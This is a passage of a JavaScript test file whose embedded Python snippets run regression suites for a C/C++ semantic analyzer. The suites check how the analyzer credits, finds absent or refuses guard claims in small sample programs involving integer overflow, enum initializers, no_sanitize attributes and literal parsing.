# M2: Integer-to-binary32 zero double rounding (4611686293305294849LL vs 4611686018427387904LL)
s2_f = "void note(float);\\nint ok(float x){ return x == 4611686293305294849LL; }\\nvoid f(float d){ if(!ok(d))return; note(d); }\\n"
r2_same = cm(s2_f, "d == 4611686293305294849LL")["claim_results"][1]
r2_diff = cm(s2_f, "d == 4611686018427387904LL")["claim_results"][1]
res["r28_m2_int_to_f32_no_double_rounding"] = (
    r2_same["passed"] is False and r2_same["matched_by"] == "interprocedural_inlined_helper_guard"
    and r2_diff["passed"] is True and r2_diff["matched_by"] == "none"
)

# M3: Integer helper testing fractional bound (x < 1.5) matches BOTH d < 1.5 AND d <= 1, rejects d <= 2
s3_i = "void note(int);\\nint ok(int x){ return x < 1.5; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
r3_frac = cm(s3_i, "d < 1.5")["claim_results"][1]
r3_int = cm(s3_i, "d <= 1")["claim_results"][1]
r3_bad = cm(s3_i, "d <= 2")["claim_results"][1]
res["r28_m3_int_helper_fractional_bound_symmetric"] = (
    r3_frac["passed"] is False and r3_frac["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_int["passed"] is False and r3_int["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_bad["passed"] is True and r3_bad["matched_by"] == "none"
)

# M4: Overflow in referenced file-scope static const int initializer refused under BOTH 1 and 0 guards
s4_1 = "static const int C = (2147483647 + 1) < 0;\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_0 = "static const int C = (2147483647 + 1) < 0;\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r4_1 = cm(s4_1, "d == C")["claim_results"][1]
r4_0 = cm(s4_0, "d == C")["claim_results"][1]
res["r28_m4_static_const_init_overflow_refused"] = (
    r4_1["passed"] is False and r4_1["matched_by"] == "incomplete_guard_probe_refused"
    and r4_0["passed"] is False and r4_0["matched_by"] == "incomplete_guard_probe_refused"
)

# M5: Unary signed overflow (-INT_MIN) in enum initializer refused under BOTH 1 and 0 guards
s5_1 = "enum { E = (-(-2147483647 - 1)) < 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_0 = "enum { E = (-(-2147483647 - 1)) < 0 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r5_1 = cm(s5_1, "d == E")["claim_results"][1]
r5_0 = cm(s5_0, "d == E")["claim_results"][1]
res["r28_m5_enum_unary_neg_intmin_refused"] = (
    r5_1["passed"] is False and r5_1["matched_by"] == "incomplete_guard_probe_refused"
    and r5_0["passed"] is False and r5_0["matched_by"] == "incomplete_guard_probe_refused"
)

# M6: Named local function pointer calling overflowing leaf refused under BOTH 1 and 0 guards
s6_1 = "static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ int (*fp)(void) = ovf; int v = fp(); if(!ok(d))return; note(d); }\\n"
s6_0 = "static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){ int (*fp)(void) = ovf; int v = fp(); if(!ok(d))return; note(d); }\\n"
r6_1 = cm(s6_1, "d == v")["claim_results"][1]
r6_0 = cm(s6_0, "d == v")["claim_results"][1]
res["r28_m6_named_fn_ptr_overflow_refused"] = (
    r6_1["passed"] is False and r6_1["matched_by"] == "incomplete_guard_probe_refused"
    and r6_0["passed"] is False and r6_0["matched_by"] == "incomplete_guard_probe_refused"
)

# M7: Callee with no_sanitize("signed-integer-overflow") refused under BOTH 1 and 0 guards
s7_1 = '__attribute__((no_sanitize("signed-integer-overflow"))) static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ int v = ovf(); if(!ok(d))return; note(d); }\\n'
s7_0 = '__attribute__((no_sanitize("signed-integer-overflow"))) static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){ int v = ovf(); if(!ok(d))return; note(d); }\\n'
r7_1 = cm(s7_1, "d == v")["claim_results"][1]
r7_0 = cm(s7_0, "d == v")["claim_results"][1]
res["r28_m7_nosanitize_callee_refused"] = (
    r7_1["passed"] is False and r7_1["matched_by"] == "incomplete_guard_probe_refused"
    and r7_0["passed"] is False and r7_0["matched_by"] == "incomplete_guard_probe_refused"
)

# L1: Short-circuited enum initializer 1 || ((2147483647 + 1) < 0) receives credit (NOT falsely refused!)
sl1 = "enum { OK_SC = 1 || ((2147483647 + 1) < 0) };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
rl1 = cm(sl1, "d == OK_SC")["claim_results"][1]
res["r28_l1_enum_short_circuit_not_refused"] = (
    rl1["passed"] is False and rl1["matched_by"] == "interprocedural_inlined_helper_guard"
)

# L2: C++17 enum (1 << 31) < 0 is well-defined and receives credit (while C11 still refuses!)
sl2 = "enum { S31 = (1 << 31) < 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
rl2_cpp = cm(sl2, "d == S31", lang="cpp")["claim_results"][1]
rl2_c = cm(sl2, "d == S31", lang="c")["claim_results"][1]
res["r28_l2_cpp17_enum_shift31_allowed_c11_refused"] = (
    rl2_cpp["passed"] is False and rl2_cpp["matched_by"] == "interprocedural_inlined_helper_guard"
    and rl2_c["passed"] is False and rl2_c["matched_by"] == "incomplete_guard_probe_refused"
)

print(json.dumps(res))
`));
  const expectedR28Keys = [
    "r28_m1_per_param_decl_identity",
    "r28_m2_int_to_f32_no_double_rounding",
    "r28_m3_int_helper_fractional_bound_symmetric",
    "r28_m4_static_const_init_overflow_refused",
    "r28_m5_enum_unary_neg_intmin_refused",
    "r28_m6_named_fn_ptr_overflow_refused",
    "r28_m7_nosanitize_callee_refused",
    "r28_l1_enum_short_circuit_not_refused",
    "r28_l2_cpp17_enum_shift31_allowed_c11_refused",
  ];
  for (const k of expectedR28Keys) {
    assert.equal(out[k], true, `R28 regression failed: ${k}`);
  }
});

test("Phase 18 Review R29 regression suite (R29-M1..M6, R29-L1..L3 delegated swap, direct global 4-way truth table, short frac, sizeof/depth/implicit enum, mutable local, per-fn nosan, C rational parser)", () => {
  const out = JSON.parse(py(`
import json
from fractions import Fraction
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: Argument-swapping delegated helper 4-way local/global truth table
s_swap = (
    "extern int d;\\nvoid note(int, int);\\n"
    "int leaf(int x, int y){ return x == 1 && y == 2; }\\n"
    "int ok(int x, int y){ return leaf(y, x); }\\n"
    "void f(int d){ if(!ok(d, ::d))return; note(d, ::d); }\\n"
)
res["r29_m1_delegated_swap_4way"] = (
    is_cred(cm(s_swap, "::d == 1", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_cred(cm(s_swap, "d == 2", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_abs(cm(s_swap, "d == 1", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_abs(cm(s_swap, "::d == 2", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
)

# M2: Direct two-arg helper 4-way local/global truth table (including POSITIVE ::d == 2!) + global mutation invalidation
s_dir = (
    "extern int d;\\nvoid note(int, int);\\n"
    "int ok(int x, int y){ return x == 1 && y == 2; }\\n"
    "void f(int d){ if(!ok(d, ::d))return; note(d, ::d); }\\n"
)
s_dir_mut = (
    "extern int d;\\nvoid note(int, int);\\nvoid touch(void);\\n"
    "int ok(int x, int y){ return x == 1 && y == 2; }\\n"
    "void f(int d){ if(!ok(d, ::d))return; touch(); note(d, ::d); }\\n"
)
res["r29_m2_direct_global_4way_and_mutation"] = (
    is_cred(cm(s_dir, "d == 1", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_cred(cm(s_dir, "::d == 2", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_abs(cm(s_dir, "::d == 1", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_abs(cm(s_dir, "d == 2", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
    and is_abs(cm(s_dir_mut, "::d == 2", lang="cpp", sink="note(d, ::d);")["claim_results"][1])
)

# M3: Losslessly promoted short parameter testing fractional bound x < 1.5
s_short = "void note(short);\\nint ok(short x){ return x < 1.5; }\\nvoid f(short d){ if(!ok(d))return; note(d); }\\n"
res["r29_m3_short_fractional_bound"] = (
    is_cred(cm(s_short, "d < 1.5")["claim_results"][1])
    and is_cred(cm(s_short, "d <= 1")["claim_results"][1])
    and is_abs(cm(s_short, "d <= 2")["claim_results"][1])
)

# M4: sizeof(int) conditional selector refuses evaluated overflow AND sizeof(int) || ... short-circuits cleanly;
# unknown sizeof(struct S) fails closed!
s4_sel_1 = "enum { E = sizeof(int) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_sel_0 = "enum { E = sizeof(int) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_sc = "enum { E = sizeof(int) || ((2147483647 + 1) < 0) };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_unk = "struct S { int a; char b; };\\nenum { E = sizeof(struct S) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r29_m4_sizeof_selector_and_short_circuit"] = (
    is_ref(cm(s4_sel_1, "d == E")["claim_results"][1])
    and is_ref(cm(s4_sel_0, "d == E")["claim_results"][1])
    and is_cred(cm(s4_sc, "d == E")["claim_results"][1])
    and is_ref(cm(s4_unk, "d == E")["claim_results"][1])
)

# M5: 75 redundant parentheses around overflowing enum initializer still refused under BOTH 1 and 0
p_l = "(" * 75
p_r = ")" * 75
s5_1 = f"enum {{ E = {p_l}(2147483647 + 1) < 0{p_r} }};\\nvoid note(int);\\nint ok(int x){{return x == 1;}}\\nvoid f(int d){{if(!ok(d))return; note(d);}}\\n"
s5_0 = f"enum {{ E = {p_l}(2147483647 + 1) < 0{p_r} }};\\nvoid note(int);\\nint ok(int x){{return x == 0;}}\\nvoid f(int d){{if(!ok(d))return; note(d);}}\\n"
res["r29_m5_deep_parens_enum_overflow_refused"] = (
    is_ref(cm(s5_1, "d == E")["claim_results"][1])
    and is_ref(cm(s5_0, "d == E")["claim_results"][1])
)

# M6: Implicit enumerator V following overflowing E refuses under BOTH 1 and 0; clean implicit successor credits
s6_bad_1 = "enum { E = (2147483647 + 1) < 0, V };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_bad_0 = "enum { E = (2147483647 + 1) < 0, V };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_ok = "enum { E = 1, V };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r29_m6_implicit_enum_predecessor_overflow"] = (
    is_ref(cm(s6_bad_1, "d == V - 1")["claim_results"][1])
    and is_ref(cm(s6_bad_0, "d == V - 1")["claim_results"][1])
    and is_cred(cm(s6_ok, "d == V - 1")["claim_results"][1])
)

# L1: Overwritten mutable local initializer (a = INT_MAX; a = 0; (a+1)==1) receives credit!
sl1 = "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ int a = 2147483647; a = 0; int v = (a + 1) == 1; if(!ok(d))return; note(d); }\\n"
res["r29_l1_mutable_local_overwritten_not_refused"] = is_cred(cm(sl1, "d == v")["claim_results"][1])

# L2: Unrelated no_sanitize("address") on constant leaf + caller arithmetic receives credit!
sl2 = '__attribute__((no_sanitize("address"))) static int one(void){ return 1; }\\nvoid note(int);\\nint ok(int x){return x == 2;}\\nvoid f(int d){ int v = one() + 1; if(!ok(d))return; note(d); }\\n'
res["r29_l2_unrelated_nosanitize_address_not_refused"] = is_cred(cm(sl2, "d == v")["claim_results"][1])

# L3: Exact C rational literal parser handles 0x1f == 31, octal 010 == 8, 0x1p0 == 1, 0x1.8p1f == 3, rejects 08
res["r29_l3_c_exact_rational_contract"] = (
    SEM._parse_c_exact_rational("0x1f") == Fraction(31)
    and SEM._parse_c_exact_rational("010") == Fraction(8)
    and SEM._parse_c_exact_rational("0x1p0") == Fraction(1)
    and SEM._parse_c_exact_rational("0x1.8p1f") == Fraction(3)
    and SEM._parse_c_exact_rational("08") is None
)

print(json.dumps(res))
`));
  const expectedR29Keys = [
    "r29_m1_delegated_swap_4way",
    "r29_m2_direct_global_4way_and_mutation",
    "r29_m3_short_fractional_bound",
    "r29_m4_sizeof_selector_and_short_circuit",
    "r29_m5_deep_parens_enum_overflow_refused",
    "r29_m6_implicit_enum_predecessor_overflow",
    "r29_l1_mutable_local_overwritten_not_refused",
    "r29_l2_unrelated_nosanitize_address_not_refused",
    "r29_l3_c_exact_rational_contract",
  ];
  for (const k of expectedR29Keys) {
    assert.equal(out[k], true, `R29 regression failed: ${k}`);
  }
});

test("Phase 18 Review R30 regression suite (R30-M1..M7, R30-L1..L2 single-global, unrelated global write, short f32, alignof, float cast, attr enum, multi-step implicit enum, split no_sanitize, strict separator)", () => {
  const out = JSON.parse(py(`
import json
from fractions import Fraction
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: Single qualified global ok(::d) and ok(ns::d) credited (and distinct decl still absent!)
s1_g = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(::d))return; note(::d); }\\n"
s1_ns = "namespace ns { extern int d; }\\nextern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(void){ if(!ok(ns::d))return; note(ns::d); }\\n"
res["r30_m1_single_qualified_global"] = (
    is_cred(cm(s1_g, "::d == 1", lang="cpp", sink="note(::d);")["claim_results"][1])
    and is_abs(cm(s1_g, "d == 1", lang="cpp", sink="note(::d);")["claim_results"][1])
    and is_cred(cm(s1_ns, "ns::d == 1", lang="cpp", sink="note(ns::d);")["claim_results"][1])
    and is_abs(cm(s1_ns, "::d == 1", lang="cpp", sink="note(ns::d);")["claim_results"][1])
)

# M2: Writing distinct global ::d = 9 does NOT invalidate guard on local d (while d = 9 DOES, and global d invalidated by ::d = 9!)
s2_loc_gwrite = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; ::d = 9; note(d); }\\n"
s2_loc_lwrite = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; d = 9; note(d); }\\n"
s2_glob_gwrite = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(void){ if(!ok(d))return; ::d = 9; note(d); }\\n"
res["r30_m2_unrelated_global_write_preserves_local"] = (
    is_cred(cm(s2_loc_gwrite, "d == 1", lang="cpp")["claim_results"][1])
    and is_abs(cm(s2_loc_lwrite, "d == 1", lang="cpp")["claim_results"][1])
    and is_abs(cm(s2_glob_gwrite, "d == 1", lang="cpp")["claim_results"][1])
)

# M3: short helper testing x < 1.5f credits BOTH d < 1.5f AND d <= 1, rejects d <= 2
s3_sf = "void note(short);\\nint ok(short x){ return x < 1.5f; }\\nvoid f(short d){ if(!ok(d))return; note(d); }\\n"
res["r30_m3_short_f32_fractional_bound"] = (
    is_cred(cm(s3_sf, "d < 1.5f")["claim_results"][1])
    and is_cred(cm(s3_sf, "d <= 1")["claim_results"][1])
    and is_abs(cm(s3_sf, "d <= 2")["claim_results"][1])
)

# M4: _Alignof on aligned typedef selecting overflowing arm refuses under BOTH 1 and 0
s4_1 = "typedef __attribute__((aligned(16))) int A;\\nenum { E = (_Alignof(A) == 16) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_0 = "typedef __attribute__((aligned(16))) int A;\\nenum { E = (_Alignof(A) == 16) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r30_m4_alignof_aligned_typedef_refused"] = (
    is_ref(cm(s4_1, "d == E")["claim_results"][1])
    and is_ref(cm(s4_0, "d == E")["claim_results"][1])
)

# M5: Floating cast (float)16777217 == 16777216 selecting overflowing arm refuses under BOTH 1 and 0
s5_1 = "enum { E = ((float)16777217 == 16777216) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_0 = "enum { E = ((float)16777217 == 16777216) ? ((2147483647 + 1) < 0) : 0 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r30_m5_float_cast_selector_refused"] = (
    is_ref(cm(s5_1, "d == E")["claim_results"][1])
    and is_ref(cm(s5_0, "d == E")["claim_results"][1])
)

# M6: Implicit enumerator V with __attribute__((deprecated)) still checks overflowing predecessor E
s6_1 = "enum { E = (2147483647 + 1) < 0, V __attribute__((deprecated)) };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s6_0 = "enum { E = (2147483647 + 1) < 0, V __attribute__((deprecated)) };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r30_m6_attributed_implicit_enum_refused"] = (
    is_ref(cm(s6_1, "d == V - 1")["claim_results"][1])
    and is_ref(cm(s6_0, "d == V - 1")["claim_results"][1])
)

# M7: Multi-step implicit enumerator chain E -> U -> V inside incomplete selector refuses under BOTH 1 and 0
s7_1 = "struct S { int a; char b; };\\nenum { E = (2147483647 + 1) < 0, U, V, W = sizeof(struct S) ? V : 0 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s7_0 = "struct S { int a; char b; };\\nenum { E = (2147483647 + 1) < 0, U, V, W = sizeof(struct S) ? V : 0 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r30_m7_multistep_implicit_enum_incomplete_selector_refused"] = (
    is_ref(cm(s7_1, "d == W - 2")["claim_results"][1])
    and is_ref(cm(s7_0, "d == W - 2")["claim_results"][1])
)

# L1: Adjacent string-literal concatenation in no_sanitize("ad" "dress") matches no_sanitize("address") (credits!)
# while no_sanitize("un" "defined") on overflowing leaf STILL refuses!
sl1_ok = '__attribute__((no_sanitize("ad" "dress"))) static int inc(int x){ return x + 1; }\\nvoid note(int);\\nint ok(int x){return x == 2;}\\nvoid f(int d){ int v = inc(1); if(!ok(d))return; note(d); }\\n'
sl1_bad = '__attribute__((no_sanitize("un" "defined"))) static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ int v = ovf(); if(!ok(d))return; note(d); }\\n'
res["r30_l1_concat_nosanitize_string_literals"] = (
    is_cred(cm(sl1_ok, "d == v")["claim_results"][1])
    and is_ref(cm(sl1_bad, "d == v")["claim_results"][1])
)

# L2: Strict C++14/C23 digit-separator placement rejects '1', 1''0, 1', 0x'1; accepts 1'000, 0x1'f, 0'10
res["r30_l2_strict_digit_separator_grammar"] = (
    SEM._parse_c_exact_rational("'1'") is None
    and SEM._parse_c_exact_rational("1''0") is None
    and SEM._parse_c_exact_rational("1'") is None
    and SEM._parse_c_exact_rational("0x'1") is None
    and SEM._parse_c_exact_rational("1'000") == Fraction(1000)
    and SEM._parse_c_exact_rational("0x1'f") == Fraction(31)
    and SEM._parse_c_exact_rational("0'10") == Fraction(8)
)

print(json.dumps(res))
`));
  const expectedR30Keys = [
    "r30_m1_single_qualified_global",
    "r30_m2_unrelated_global_write_preserves_local",
    "r30_m3_short_f32_fractional_bound",
    "r30_m4_alignof_aligned_typedef_refused",
    "r30_m5_float_cast_selector_refused",
    "r30_m6_attributed_implicit_enum_refused",
    "r30_m7_multistep_implicit_enum_incomplete_selector_refused",
    "r30_l1_concat_nosanitize_string_literals",
    "r30_l2_strict_digit_separator_grammar",
  ];
  for (const k of expectedR30Keys) {
    assert.equal(out[k], true, `R30 regression failed: ${k}`);
  }
});

test("Phase 18 Review R31 regression suite (R31-M1..M5, R31-L1..L2 AST decl-ID write/extern/whitespace, d==::d, typedef const, float-to-int UB, raw string no_sanitize, strict canon float)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: Earlier ended block { int d = 0; } AND block-scope extern int d; STILL invalidate global d on ::d = 9!
s1_blk = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(void){ { int d = 0; (void)d; } if(!ok(d))return; ::d = 9; note(d); }\\n"
s1_ext = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(void){ extern int d; if(!ok(d))return; ::d = 9; note(d); }\\n"
s1_ok  = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(void){ { int d = 0; (void)d; } if(!ok(d))return; note(d); }\\n"
res["r31_m1_ast_decl_id_global_write_invalidates"] = (
    is_abs(cm(s1_blk, "d == 1", lang="cpp")["claim_results"][1])
    and is_abs(cm(s1_ext, "d == 1", lang="cpp")["claim_results"][1])
    and is_cred(cm(s1_ok, "d == 1", lang="cpp")["claim_results"][1])
)

# M2: Whitespace in :: d = 9 still preserves proven guard on distinct local parameter d!
s2_ws = "extern int d;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; :: d = 9; note(d); }\\n"
res["r31_m2_whitespace_global_write_preserves_local"] = is_cred(cm(s2_ws, "d == 1", lang="cpp")["claim_results"][1])

# M3: Distinct declarations with same bare name (d == ::d and ::d == d) credited; tautology d == d still rejected!
s3_same = "const int d = 1;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r31_m3_distinct_decl_same_bare_name_claim"] = (
    is_cred(cm(s3_same, "d == ::d", lang="cpp")["claim_results"][1])
    and is_cred(cm(s3_same, "::d == d", lang="cpp")["claim_results"][1])
    and is_abs(cm(s3_same, "d == d", lang="cpp")["claim_results"][1])
)

# M4: typedef const int CI; CI C = overflow; enum { E = C }; refused under BOTH 1 and 0!
s4_1 = "typedef const int CI;\\nCI C = (2147483647 + 1) < 0;\\nenum { E = C };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_0 = "typedef const int CI;\\nCI C = (2147483647 + 1) < 0;\\nenum { E = C };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r31_m4_typedef_const_overflow_refused"] = (
    is_ref(cm(s4_1, "d == E", lang="cpp")["claim_results"][1])
    and is_ref(cm(s4_0, "d == E", lang="cpp")["claim_results"][1])
)

# M5: Out-of-range FloatingToIntegral (int)1e100 refused under BOTH 1 and 0; in-range (int)2.0 == 2 credited!
s5_bad_1 = "enum { E = (int)1e100 == 2147483647 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_bad_0 = "enum { E = (int)1e100 == 2147483647 };\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_ok    = "enum { E = (int)2.0 == 2 };\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r31_m5_float_to_int_overflow_refused_inrange_credited"] = (
    is_ref(cm(s5_bad_1, "d == E")["claim_results"][1])
    and is_ref(cm(s5_bad_0, "d == E")["claim_results"][1])
    and is_cred(cm(s5_ok, "d == E")["claim_results"][1])
)

# L1: C++ raw string literal no_sanitize(R"(address)") receives credit; no_sanitize(R"(undefined)") on overflow refuses!
sl1_ok  = '__attribute__((no_sanitize(R"(address)"))) static int inc(int x){ return x + 1; }\\nvoid note(int);\\nint ok(int x){return x == 2;}\\nvoid f(int d){ int v = inc(1); if(!ok(d))return; note(d); }\\n'
sl1_bad = '__attribute__((no_sanitize(R"(undefined)"))) static int ovf(void){ int a = 2147483647; return (a + 1) < 0; }\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ int v = ovf(); if(!ok(d))return; note(d); }\\n'
res["r31_l1_cpp_raw_string_nosanitize"] = (
    is_cred(cm(sl1_ok, "d == v", lang="cpp")["claim_results"][1])
    and is_ref(cm(sl1_bad, "d == v", lang="cpp")["claim_results"][1])
)

# L2: _canon_c_float_atom strictly rejects invalid tokens 08, 1_0, 1ff (no Python float fallback!)
res["r31_l2_canon_c_float_no_python_fallback"] = (
    SEM._canon_c_float_atom("08", "double") is None
    and SEM._canon_c_float_atom("1_0", "double") is None
    and SEM._canon_c_float_atom("1ff", "float") is None
    and SEM._canon_c_float_atom("1.5f", "float") is not None
)

print(json.dumps(res))
`));
  const expectedR31Keys = [
    "r31_m1_ast_decl_id_global_write_invalidates",
    "r31_m2_whitespace_global_write_preserves_local",
    "r31_m3_distinct_decl_same_bare_name_claim",
    "r31_m4_typedef_const_overflow_refused",
    "r31_m5_float_to_int_overflow_refused_inrange_credited",
    "r31_l1_cpp_raw_string_nosanitize",
    "r31_l2_canon_c_float_no_python_fallback",
  ];
  for (const k of expectedR31Keys) {
    assert.equal(out[k], true, `R31 regression failed: ${k}`);
  }
});

test("Phase 18 Review R32 regression suite (R32-M1..M9 complex lvalue, nested arrow alias, C++ ref vs val call, asm output, 2^63 float-to-llong, user ctor UB, ended shadow scope, unused arg write, disjoint struct/union paths)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r):
    return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"

def is_abs(r):
    return r["passed"] is True and r["matched_by"] == "none"

def is_ref(r):
    return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

# M1: C++ comma lvalue ((void)0, d) = 9 and conditional lvalue (b ? d : e) = 9 invalidate guard!
s1_comma = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; ((void)0, d) = 9; note(d); }\\n"
s1_cond  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e, int b){ if(!ok(d))return; (b ? d : e) = 9; note(d); }\\n"
res["r32_m1_cpp_complex_lvalue_invalidates"] = (
    is_abs(cm(s1_comma, "d == 1", lang="cpp")["claim_results"][1])
    and is_abs(cm(s1_cond, "d == 1", lang="cpp")["claim_results"][1])
)

# M2: Nested pointer-member write q->inner.a = 9 invalidates guard on p->inner.a!
s2_nest = "struct In{ int a; };\\nstruct Out{ struct In inner; };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(struct Out *p, struct Out *q){ if(!ok(p->inner.a))return; q->inner.a = 9; note(p->inner.a); }\\n"
res["r32_m2_nested_arrow_member_alias_invalidates"] = is_abs(
    cm(s2_nest, "p->inner.a == 1", sink="note(p->inner.a);")["claim_results"][1]
)

# M3: C++ method taking int& invalidates; free function taking int by value preserves credit!
s3_mref = "struct S{ void m(int &r){ r = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ S s; if(!ok(d))return; s.m(d); note(d); }\\n"
s3_fval = "void noop(int x){ (void)x; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; noop(d); note(d); }\\n"
res["r32_m3_cpp_ref_vs_byval_call_semantics"] = (
    is_abs(cm(s3_mref, "d == 1", lang="cpp")["claim_results"][1])
